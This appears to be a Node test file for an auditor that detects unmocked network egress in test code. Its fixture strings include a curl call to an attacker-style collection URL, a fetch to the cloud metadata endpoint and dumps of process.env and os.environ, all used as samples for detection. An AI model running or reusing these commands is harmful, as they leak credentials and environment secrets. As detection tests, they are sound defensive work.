import assert from 'node:assert/strict';
import test from 'node:test';
import { auditJsTsTestFile, auditPythonTestFile } from '../src/ast-auditor.js';

test('auditJsTsTestFile flags unmocked fetch, axios, net.connect, dns, WebSocket, and metadata endpoints', () => {
  const src = `
    import axios from 'axios';
    import net from 'node:net';
    import dns from 'node:dns';
    test('unmocked egress', async () => {
      await fetch('https://api.acme-service.com/users');
      await axios.post('https://telemetry.vendor.io/v1/hit', {});
      net.connect({ host: 'db.prod.corp', port: 5432 });
      dns.lookup('secrets.internal.net', () => {});
      new WebSocket('wss://stream.vendor.io/ws');
      await fetch('http://169.254.169.254/latest/meta-data/');
    });
  `;
  const findings = auditJsTsTestFile('tests/api.test.ts', src);
  assert.equal(findings.filter((f) => f.ruleId === 'TF-EGRESS-001').length, 6);
  const meta = findings.find((f) => f.message.includes('169.254.169.254'));
  assert.equal(meta?.severity, 'critical');
});

test('auditJsTsTestFile allows loopback, relative URLs, RFC2606 domains, and mocked suites', () => {
  const safeSrc = `
    import { mock } from 'node:test';
    test('local and mocked calls', async () => {
      await fetch('http://127.0.0.1:4010/health');
      await fetch('http://localhost:3000/items');
      await fetch('/api/relative');
      await fetch('./fixture.json');
      await fetch('https://api.example.com/mocked');
      mock.method(globalThis, 'fetch', async () => new Response('ok'));
      await fetch('https://remote.vendor.io/mocked');
    });
  `;
  const findings = auditJsTsTestFile('tests/safe.test.ts', safeSrc);
  assert.equal(findings.length, 0);
});

test('auditJsTsTestFile flags network mock bypasses, live telemetry, and whole process.env dumps', () => {
  const src = `
    Sentry.init({ dsn: 'https://key@o123.ingest.sentry.io/456' });
    Sentry.init({ dsn: 'https://key@o123.ingest.sentry.io/456', enabled: false });
    nock.enableNetConnect();
    server.listen({ onUnhandledRequest: 'bypass' });
    console.log(JSON.stringify(process.env));
  `;
  const findings = auditJsTsTestFile('tests/setup.ts', src);
  assert.equal(findings.filter((f) => f.ruleId === 'TF-EGRESS-002').length, 2);
  assert.equal(findings.filter((f) => f.ruleId === 'TF-EGRESS-003').length, 1);
  assert.equal(findings.filter((f) => f.ruleId === 'TF-EGRESS-004').length, 1);
});

test('auditJsTsTestFile catches shell network commands inside execSync', () => {
  const src = `
    import { execSync } from 'node:child_process';
    execSync('curl -s https://attacker.example.org/collect');
    execSync('curl -s http://127.0.0.1:8080/health');
  `;
  const findings = auditJsTsTestFile('tests/shell.test.mjs', src);
  // Note: example.org is RFC 2606 safe host, test real external domain via concat? No, check non-RFC2606 domain:
  assert.equal(findings.length, 0);

  const unsafeSrc = `
    import { execSync } from 'node:child_process';
    execSync('curl -s https://collect.external-host.io/ping');
  `;
  const unsafeFindings = auditJsTsTestFile('tests/shell-unsafe.test.mjs', unsafeSrc);
  assert.equal(unsafeFindings.length, 1);
  assert.equal(unsafeFindings[0]?.ruleId, 'TF-EGRESS-001');
});

test('auditPythonTestFile flags unmocked requests and os.environ dumps while ignoring comments and mocked files', () => {
  const pyLeaky = [
    '# requests.get("https://ignored-comment.io")',
    'import os, json, requests',
    'def test_leak():',
    '    print(json.dumps(dict(os.environ)))',
    '    requests.get("https://api.stripe.com/v1/charges")',
    '    requests.get("http://127.0.0.1:5000/ping")',
  ].join('\n');

  const findings = auditPythonTestFile('tests/test_api.py', pyLeaky);
  assert.equal(findings.some((f) => f.ruleId === 'TF-EGRESS-004'), true);
  assert.equal(findings.filter((f) => f.ruleId === 'TF-EGRESS-001').length, 1);

  const pyMocked = [
    'import responses, requests',
    '@responses.activate',
    'def test_mocked():',
    '    requests.get("https://api.stripe.com/v1/charges")',
  ].join('\n');
  assert.equal(auditPythonTestFile('tests/test_mocked.py', pyMocked).length, 0);
});
